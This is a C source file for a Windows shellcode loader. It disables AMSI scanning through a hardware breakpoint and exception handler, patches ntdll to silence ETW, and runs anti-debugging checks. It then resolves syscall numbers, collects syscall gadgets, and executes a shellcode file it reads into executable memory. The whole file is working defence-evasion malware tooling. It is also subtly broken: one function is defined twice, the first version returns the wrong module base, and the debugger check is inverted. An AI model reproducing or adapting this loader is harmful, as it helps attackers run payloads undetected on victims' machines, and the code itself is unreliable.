#include "fixed_all.h"
#include <windows.h>
#include <stdlib.h>
#include <string.h>
#include <stdio.h>
#include <intrin.h>


static void* _get_ntdll_base(void) {
    #if defined(_WIN64)
    void* peb = (void*)__readgsqword(0x60);
    #else
    void* peb = (void*)__readfsdword(0x30);
    #endif

    if (!peb) return 0;
    return *(void**)((unsigned char*)peb + 0x10);
}

static unsigned long _hash_string(const char* str) {
    unsigned long h = 5381;
    int c;
    while ((c = *str++)) h = ((h << 5) + h) + c;
    return h;
}

static void* _resolve_export(void* module, unsigned long hash_target) {
    if (!module) return 0;

    unsigned char* base = (unsigned char*)module;
    unsigned int dos_sig = *(unsigned int*)base;
    if (dos_sig != 0x5A4D) return 0;

    unsigned int nt_offset = *(unsigned int*)(base + 0x3C);
    if (nt_offset > 1024) return 0;

    unsigned int nt_sig = *(unsigned int*)(base + nt_offset);
    if (nt_sig != 0x4550) return 0;

    unsigned char* nt_hdr = base + nt_offset;
    unsigned int exp_rva = *(unsigned int*)(nt_hdr + 0x88);
    if (!exp_rva) return 0;

    unsigned char* exp_dir = base + exp_rva;
    unsigned int num_names = *(unsigned int*)(exp_dir + 0x18);
    unsigned char* names_ptr = base + *(unsigned int*)(exp_dir + 0x20);
    unsigned char* funcs_ptr = base + *(unsigned int*)(exp_dir + 0x1C);
    unsigned short* ords_ptr = (unsigned short*)(base + *(unsigned int*)(exp_dir + 0x24));

    for (unsigned int i = 0; i < num_names; i++) {
        unsigned char* name_addr = base + *(unsigned int*)(names_ptr + (i * 4));
        if (_hash_string((const char*)name_addr) == hash_target) {
            unsigned short ord = ords_ptr[i];
            return (void*)(base + *(unsigned int*)(funcs_ptr + (ord * 4)));
        }
    }

    return 0;
}


static void* _veh_handle = 0;
static void* _amsi_scan_addr = 0;

static long _veh_handler(struct _EXCEPTION_POINTERS* exc_info) {
    if (!exc_info) return EXCEPTION_CONTINUE_SEARCH;

    if (exc_info->ExceptionRecord->ExceptionCode != EXCEPTION_SINGLE_STEP)
        return EXCEPTION_CONTINUE_SEARCH;

    #if defined(_WIN64)
    if (exc_info->ContextRecord->Rip != (unsigned long long)_amsi_scan_addr)
        return EXCEPTION_CONTINUE_SEARCH;
    exc_info->ContextRecord->Rax = 0;
    #else
    if (exc_info->ContextRecord->Eip != (unsigned long)_amsi_scan_addr)
        return EXCEPTION_CONTINUE_SEARCH;
    exc_info->ContextRecord->Eax = 0;
    #endif

    return EXCEPTION_CONTINUE_EXECUTION;
}

typedef void* (__cdecl *fn_veh)(long, void*);

static int _set_dr0(void* addr) {
    CONTEXT ctx = {0};
    ctx.ContextFlags = CONTEXT_FULL | CONTEXT_DEBUG_REGISTERS;

    if (!GetThreadContext(GetCurrentThread(), &ctx))
        return 0;

    #if defined(_WIN64)
    ctx.Dr0 = (unsigned long long)addr;
    #else
    ctx.Dr0 = (unsigned long)addr;
    #endif

    ctx.Dr7 &= ~0xF0000;
    ctx.Dr7 |= 0x1;

    if (!SetThreadContext(GetCurrentThread(), &ctx))
        return 0;

    return 1;
}

static int _clear_dr0(void) {
    CONTEXT ctx = {0};
    ctx.ContextFlags = CONTEXT_FULL | CONTEXT_DEBUG_REGISTERS;

    if (!GetThreadContext(GetCurrentThread(), &ctx))
        return 0;

    ctx.Dr0 = 0;
    ctx.Dr7 &= ~0x1;

    if (!SetThreadContext(GetCurrentThread(), &ctx))
        return 0;

    return 1;
}

static void* _get_amsi_module(void) {
    void* h = GetModuleHandleA("amsi.dll");
    if (!h) {
        h = LoadLibraryA("amsi.dll");
        if (!h) return 0;
    }
    return h;
}


static void* _get_ntdll_base(void) {
    #if defined(_WIN64)
    void* peb = (void*)__readgsqword(0x60);
    #else
    void* peb = (void*)__readfsdword(0x30);
    #endif

    if (!peb) return 0;

    void** ldr_ptr = (void**)((unsigned char*)peb + 0x18);
    void* ldr = *ldr_ptr;
    if (!ldr) return 0;

    void** list_ptr = (void**)((unsigned char*)ldr + 0x20);
    void* list_head = *list_ptr;
    void** entry = (void**)list_head;

    if (!entry || entry == (void**)list_head) return 0;
    entry = *(void***)entry;
    if (!entry || entry == (void**)list_head) return 0;

    return *(void**)((unsigned char*)entry + 0x20);
}


static int _check_peb_flag(void) {
    #if defined(_WIN64)
    void* peb = (void*)__readgsqword(0x60);
    #else
    void* peb = (void*)__readfsdword(0x30);
    #endif

    if (!peb) return 0;

    unsigned char being_debugged = *(unsigned char*)((unsigned char*)peb + 2);
    if (being_debugged) return 1;

    unsigned long nt_global_flag = *(unsigned long*)((unsigned char*)peb + 0x68);
    if (nt_global_flag & 0x70) return 1;

    return 0;
}

static int _check_heap_flags(void) {
    #if defined(_WIN64)
    void* peb = (void*)__readgsqword(0x60);
    #else
    void* peb = (void*)__readfsdword(0x30);
    #endif

    if (!peb) return 0;

    void* heap = *(void**)((unsigned char*)peb + 0x30);
    if (!heap) return 0;

    unsigned long flags = *(unsigned long*)((unsigned char*)heap + 0x14);
    unsigned long force_flags = *(unsigned long*)((unsigned char*)heap + 0x18);

    if ((flags & 0x40000000) || (force_flags & 0x40000000)) return 1;

    return 0;
}

static unsigned long long _rdtsc_diff(void) {
    unsigned long long t1 = __rdtsc();
    for (volatile int i = 0; i < 100; i++);
    unsigned long long t2 = __rdtsc();
    return t2 - t1;
}

static int _check_timing(void) {
    unsigned long long diff1 = _rdtsc_diff();
    unsigned long long diff2 = _rdtsc_diff();

    if (diff1 > 1000 || diff2 > 1000) return 1;

    return 0;
}


int _patch_amsi(void) {
    void* amsi_base = _get_amsi_module();
    if (!amsi_base) return 0;

    void* target = _resolve_export(amsi_base, 0x29FCD18EU);
    if (!target) return 0;

    _amsi_scan_addr = target;

    fn_veh add_veh = (fn_veh)GetProcAddress(GetModuleHandleA("kernel32.dll"), "AddVectoredExceptionHandler");
    if (!add_veh) return 0;

    _veh_handle = add_veh(1, (void*)_veh_handler);
    if (!_veh_handle) return 0;

    if (!_set_dr0(target)) return 0;

    return 1;
}


int _patch_etw(void) {
    void* ntdll = _get_ntdll_base();
    if (!ntdll) return 0;

    void* target = _resolve_export(ntdll, 0x24A8D022U);
    if (!target) return 0;

    unsigned long old_protect = 0;
    if (!VirtualProtect(target, 16, PAGE_EXECUTE_READWRITE, &old_protect))
        return 0;

    unsigned char* patch_ptr = (unsigned char*)target;
    patch_ptr[0] = 0xB8u;
    *(unsigned int*)(patch_ptr + 1) = 0xC0000022u;
    patch_ptr[5] = 0xC3u;

    unsigned long tmp_protect = 0;
    VirtualProtect(target, 16, old_protect, &tmp_protect);

    typedef int (NTAPI *fn_flush)(void*, void*, unsigned long);
    fn_flush flush_fn = (fn_flush)_resolve_export(ntdll, 0x80183ADFU);
    if (flush_fn) flush_fn((void*)-1, target, 16);

    return 1;
}


int _check_debug(void) {
    if (_check_peb_flag()) return 1;
    if (_check_heap_flags()) return 1;
    if (_check_timing()) return 1;

    typedef int (WINAPI *fn_is_debugger_present)(void);
    fn_is_debugger_present is_present = (fn_is_debugger_present)GetProcAddress(GetModuleHandleA("kernel32.dll"), "IsDebuggerPresent");
    if (is_present && is_present()) return 1;

    typedef int (WINAPI *fn_check_remote)(void*, void*);
    fn_check_remote check_remote = (fn_check_remote)GetProcAddress(GetModuleHandleA("kernel32.dll"), "CheckRemoteDebuggerPresent");
    if (check_remote) {
        int result = 0;
        check_remote((void*)-1, &result);
        if (result) return 1;
    }

    typedef int (NTAPI *fn_query_info)(void*, int, void*, unsigned long, unsigned long*);
    fn_query_info query_info = (fn_query_info)GetProcAddress(GetModuleHandleA("ntdll.dll"), "NtQueryInformationProcess");
    if (query_info) {
        void* debug_port = 0;
        unsigned long ret_len = 0;
        int status = query_info((void*)-1, 7, &debug_port, sizeof(debug_port), &ret_len);
        if (status >= 0 && debug_port) return 1;
    }

    return 0;
}


int _resolve_ssn(void* ntdll, const char* func_name, unsigned short* ssn) {
    if (!ntdll || !func_name || !ssn) return 0;

    unsigned char* base = (unsigned char*)ntdll;
    unsigned int dos_sig = *(unsigned int*)base;
    if (dos_sig != 0x5A4D) return 0;

    unsigned int nt_offset = *(unsigned int*)(base + 0x3C);
    unsigned int nt_sig = *(unsigned int*)(base + nt_offset);
    if (nt_sig != 0x4550) return 0;

    unsigned char* nt_hdr = base + nt_offset;
    unsigned int exp_rva = *(unsigned int*)(nt_hdr + 0x88);
    if (!exp_rva) return 0;

    unsigned char* exp_dir = base + exp_rva;
    unsigned int num_names = *(unsigned int*)(exp_dir + 0x18);
    unsigned char* names_ptr = base + *(unsigned int*)(exp_dir + 0x20);
    unsigned char* funcs_ptr = base + *(unsigned int*)(exp_dir + 0x1C);
    unsigned short* ords_ptr = (unsigned short*)(base + *(unsigned int*)(exp_dir + 0x24));

    for (unsigned int i = 0; i < num_names; i++) {
        unsigned char* name_addr = base + *(unsigned int*)(names_ptr + (i * 4));

        int match = 1;
        unsigned int j = 0;
        while (func_name[j] && name_addr[j]) {
            if (func_name[j] != name_addr[j]) {
                match = 0;
                break;
            }
            j++;
        }

        if (!match || func_name[j] != 0 || name_addr[j] != 0) continue;

        unsigned short ord = ords_ptr[i];
        unsigned char* func_addr = base + *(unsigned int*)(funcs_ptr + (ord * 4));

        unsigned char opcode_1 = func_addr[0];
        unsigned char opcode_2 = func_addr[1];

        if (opcode_1 == 0x4C && opcode_2 == 0x8B) {
            unsigned short ssn_val = *(unsigned short*)(func_addr + 4);
            unsigned char check_byte = func_addr[6];

            if (check_byte == 0xC3 || (check_byte == 0x90 && func_addr[7] == 0xC3)) {
                *ssn = ssn_val;
                return 1;
            }
        }
    }

    return 0;
}


void** _build_gadget_pool(void* ntdll, unsigned int* count) {
    if (!ntdll || !count) return 0;

    void** pool = (void**)malloc(256 * sizeof(void*));
    if (!pool) return 0;

    unsigned char* base = (unsigned char*)ntdll;
    unsigned char* text_start = base + 0x1000;
    unsigned char* text_end = base + 0x100000;
    unsigned int found = 0;

    for (unsigned char* ptr = text_start; ptr < text_end - 2; ptr++) {
        if (ptr[0] == 0x0F && ptr[1] == 0x05 && ptr[2] == 0xC3) {
            if (found < 256) {
                pool[found] = (void*)ptr;
                found++;
            }
        }
    }

    *count = found;
    return pool;
}


int main(int argc, char* argv[]) {
    if (argc < 2) {
        printf("[ERROR] Usage: loader.exe <shellcode.bin>\n");
        return 1;
    }

    FILE* fp = fopen(argv[1], "rb");
    if (!fp) {
        printf("[ERROR] Cannot open shellcode file: %s\n", argv[1]);
        return 1;
    }

    fseek(fp, 0, SEEK_END);
    unsigned long payload_size = ftell(fp);
    fseek(fp, 0, SEEK_SET);

    unsigned char* payload = (unsigned char*)malloc(payload_size);
    if (!payload) {
        printf("[ERROR] Memory allocation failed\n");
        fclose(fp);
        return 1;
    }

    if (fread(payload, 1, payload_size, fp) != payload_size) {
        printf("[ERROR] Failed to read shellcode\n");
        free(payload);
        fclose(fp);
        return 1;
    }

    fclose(fp);

    printf("[INFO] Loaded shellcode: %lu bytes\n", payload_size);

    printf("[INFO] Applying AMSI bypass...\n");
    if (!_patch_amsi()) {
        printf("[ERROR] AMSI bypass failed\n");
        free(payload);
        return 1;
    }

    printf("[INFO] Applying ETW bypass...\n");
    if (!_patch_etw()) {
        printf("[ERROR] ETW bypass failed\n");
        free(payload);
        return 1;
    }

    printf("[INFO] Applying anti-debug...\n");
    if (!_check_debug()) {
        printf("[WARNING] Debugger detected, continuing anyway\n");
    }

    DWORD old_protect = 0;
    if (!VirtualProtect(payload, payload_size, PAGE_EXECUTE_READWRITE, &old_protect)) {
        printf("[ERROR] VirtualProtect failed\n");
        free(payload);
        return 1;
    }

    printf("[INFO] Executing shellcode...\n");
    ((void (*)())payload)();

    printf("[INFO] Shellcode returned\n");

    VirtualProtect(payload, payload_size, old_protect, &old_protect);
    free(payload);
    return 0;
}
